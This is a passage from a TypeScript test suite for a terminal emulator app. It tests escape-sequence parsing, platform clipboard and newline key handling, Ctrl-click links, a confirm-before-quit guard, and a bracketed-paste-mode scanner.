			["\x1b[", "38;2", -1],
			// Control characters inside a CSI or an OSC do not end it, and BEL ends only an OSC.
			["\x1b[", "\r\n31mx", 5],
			["\x1b]", "0;a\nb\x07x", 6],
			["\x1bP", "a\x07b\x1b\\", 3],
			["\x1b]", "a\x9cx", 2],
			["\x1bP", "a\x9cx", 2],
			["\x1b]", "\x18x", 1],
			["\x1b[", "3\u00e9x", 1],
			["\x1b", "\u00e9x", 0],
			// An ESC ends a sequence and is not part of it, so the `\` of a cut ESC \ is.
			["\x1b[", "\x1b[0m", 0],
			["\x1b", "\\x", 1],
			["\x1b(", "Bx", 1],
		];
		expect(ends.map(([open, text]) => [open, text, sequenceEnd(open, text)])).toEqual(ends);
		expect(["plain", "\x1b[0m", "\x1b", "a\x1b[3", "\x1b]0;t", "\x1bP1", "\x1b("].map(unfinishedSequence)).toEqual(["", "", "\x1b", "\x1b[", "\x1b]", "\x1bP", "\x1b("]);
	});
});

describe("keys and clicks in a terminal", () => {
	test("on Linux and Windows, Ctrl+Shift+C copies and Ctrl+Shift+V pastes; Ctrl+C stays the program's", () => {
		expect(clipboardKey(keydown("C", { ctrlKey: true, shiftKey: true }), false)).toBe("copy");
		expect(clipboardKey(keydown("V", { ctrlKey: true, shiftKey: true }), false)).toBe("paste");
		expect(clipboardKey(keydown("c", { ctrlKey: true }), false)).toBeNull();
		expect(clipboardKey(keydown("v", { ctrlKey: true }), false)).toBeNull();
		expect(clipboardKey({ ...keydown("C", { ctrlKey: true, shiftKey: true }), type: "keyup" }, false)).toBeNull();
	});

	test("on macOS, Cmd+C and Cmd+V", () => {
		expect(clipboardKey(keydown("c", { metaKey: true }), true)).toBe("copy");
		expect(clipboardKey(keydown("v", { metaKey: true }), true)).toBe("paste");
		expect(clipboardKey(keydown("c", { ctrlKey: true }), true)).toBeNull();
	});

	test("Ctrl+C and Ctrl+V are copy and paste keys only while the setting is on, never on macOS or with another modifier (issue 901)", () => {
		const c = keydown("c", { ctrlKey: true });
		const v = keydown("v", { ctrlKey: true });
		expect([ctrlClipboardKey(c, false, true), ctrlClipboardKey(v, false, true)]).toEqual(["copy", "paste"]);
		// Caps Lock types the capital without Shift.
		expect(ctrlClipboardKey(keydown("C", { ctrlKey: true }), false, true)).toBe("copy");
		expect([ctrlClipboardKey(c, false, false), ctrlClipboardKey(v, false, false)]).toEqual([null, null]);
		expect([ctrlClipboardKey(c, true, true), ctrlClipboardKey(v, true, true)]).toEqual([null, null]);
		for (const more of [{ shiftKey: true }, { altKey: true }, { metaKey: true }, { ctrlKey: false }]) expect(ctrlClipboardKey(keydown("v", { ctrlKey: true, ...more }), false, true)).toBeNull();
		expect(ctrlClipboardKey({ ...c, type: "keyup" }, false, true)).toBeNull();
		expect(ctrlClipboardKey(keydown("x", { ctrlKey: true }), false, true)).toBeNull();
	});

	test("Shift+Enter adds a new line like Alt+Enter; Enter, Alt+Enter and other combinations stay the program's", () => {
		expect(newLineKey(keydown("Enter", { shiftKey: true }))).toBe(true);
		expect(newLineKey(keydown("Enter"))).toBe(false);
		expect(newLineKey(keydown("Enter", { altKey: true }))).toBe(false);
		expect(newLineKey(keydown("Enter", { ctrlKey: true, shiftKey: true }))).toBe(false);
		expect(newLineKey(keydown("Enter", { shiftKey: true, altKey: true }))).toBe(false);
		expect(newLineKey(keydown("Enter", { shiftKey: true, metaKey: true }))).toBe(false);
		expect(newLineKey(keydown("a", { shiftKey: true }))).toBe(false);
		// Only the key press itself, so one press adds one new line.
		expect(newLineKey({ ...keydown("Enter", { shiftKey: true }), type: "keypress" })).toBe(false);
		expect(newLineKey({ ...keydown("Enter", { shiftKey: true }), type: "keyup" })).toBe(false);
	});

	test("a link opens on a click with Ctrl, or Cmd on macOS, never on a plain click", () => {
		expect(opensLink({ ctrlKey: true, metaKey: false }, false)).toBe(true);
		expect(opensLink({ ctrlKey: false, metaKey: false }, false)).toBe(false);
		expect(opensLink({ ctrlKey: false, metaKey: true }, true)).toBe(true);
		expect(opensLink({ ctrlKey: true, metaKey: false }, true)).toBe(false);
	});

	test("output that leaves a full-screen program's screen on is noticed", () => {
		expect(leftInAlternateScreen("prompt\x1b[?1049hvim screen")).toBe(true);
		expect(leftInAlternateScreen("\x1b[?1049hvim\x1b[?1049lprompt")).toBe(false);
		expect(leftInAlternateScreen("\x1b[?47hold")).toBe(true);
		expect(leftInAlternateScreen("plain")).toBe(false);
	});
});

describe("asking before quitting", () => {
	function guard(options: { live?: number; shown?: boolean | "throws"; quits?: boolean; ends?: boolean } = {}) {
		const calls: string[] = [];
		let live = options.live ?? 1;
		const quitGuard = createQuitGuard({
			liveCount: () => live,
			ask: async count => {
				calls.push(`ask ${count}`);
				if (options.shown === "throws") throw new Error("timed out");
				return options.shown ?? true;
			},
			endAll: async () => {
				calls.push("end all");
				if (options.ends ?? true) live = 0;
			},
			quit: () => {
				calls.push("quit");
				return options.quits ?? true;
			},
		});
		return { quitGuard, calls };
	}

	test("with no terminal running, quitting goes ahead and nobody is asked", () => {
		const { quitGuard, calls } = guard({ live: 0 });
		expect(quitGuard.mayQuit()).toBe(true);
		expect(calls).toEqual([]);
	});

	test("with terminals running, it waits and the window asks, once while the question is on its way", async () => {
		const { quitGuard, calls } = guard({ live: 2 });
		expect(quitGuard.mayQuit()).toBe(false);
		expect(quitGuard.mayQuit()).toBe(false);
		await Bun.sleep(0);
		expect(calls).toEqual(["ask 2"]);
		// After the window showed it, a new try asks again, as for a window that was reloaded.
		expect(quitGuard.mayQuit()).toBe(false);
		await Bun.sleep(0);
		expect(calls).toEqual(["ask 2", "ask 2"]);
	});

	test("agreeing ends every terminal, then quits, and quitting then goes ahead", async () => {
		const { quitGuard, calls } = guard();
		expect(await quitGuard.confirm()).toBe(true);
		expect(calls).toEqual(["end all", "quit"]);
		expect(quitGuard.mayQuit()).toBe(true);
	});

	test("when something else keeps the app open, the next try asks again", async () => {
		const { quitGuard, calls } = guard({ quits: false, ends: false });
		// Answered, so a restart can stop its waiter rather than start a second app later.
		expect(await quitGuard.confirm()).toBe(false);
		expect(quitGuard.mayQuit()).toBe(false);
		await Bun.sleep(0);
		expect(calls).toEqual(["end all", "quit", "ask 1"]);
	});

	test("a window that does not say in time that it shows the question cannot ask anyone, so the app quits", async () => {
		// As when Electrobun's native side already stopped drawing the window, which it does on SIGTERM.
		for (const shown of ["throws", false] as const) {
			const { quitGuard, calls } = guard({ shown });
			expect(quitGuard.mayQuit()).toBe(false);
			await Bun.sleep(5);
			expect(calls).toEqual(["ask 1", "end all", "quit"]);
			expect(quitGuard.mayQuit()).toBe(true);
		}
	});
});

describe("the mock shell's sample", () => {
	test("every row of the first box is as wide as the others, so its right edge is straight", async () => {
		const { terminalSample } = await import("../src/mainview/terminal-sample");
		const rows = terminalSample().split("\r\n").slice(0, 6);
		expect(new Set(rows.map(row => [...row].length)).size).toBe(1);
	});
});

describe("the paste mode scanner's start", () => {
	test("answers each time paste mode was turned on or off, in order, also over two parts", () => {
		const scanner = createPasteModeScanner(true);
		expect(scanner.scan("ls\x1b[?2004l\r\nout\x1b[?2004h$ \x1b[?20")).toEqual([false, true]);
		expect(scanner.scan("04l\x1b[?25h\x1bc")).toEqual([false, false]);
		expect(scanner.scan("plain")).toEqual([]);
	});

	test("begins on when the host knew the program had turned bracketed paste on, and follows what it prints after", () => {
		const scanner = createPasteModeScanner(true);
		expect(scanner.on()).toBe(true);
		scanner.scan("\x1b[?2004l");
		expect(scanner.on()).toBe(false);
		expect(createPasteModeScanner().on()).toBe(false);
		const again = createPasteModeScanner(true);
		again.reset();
		expect(again.on()).toBe(false);
	});
});
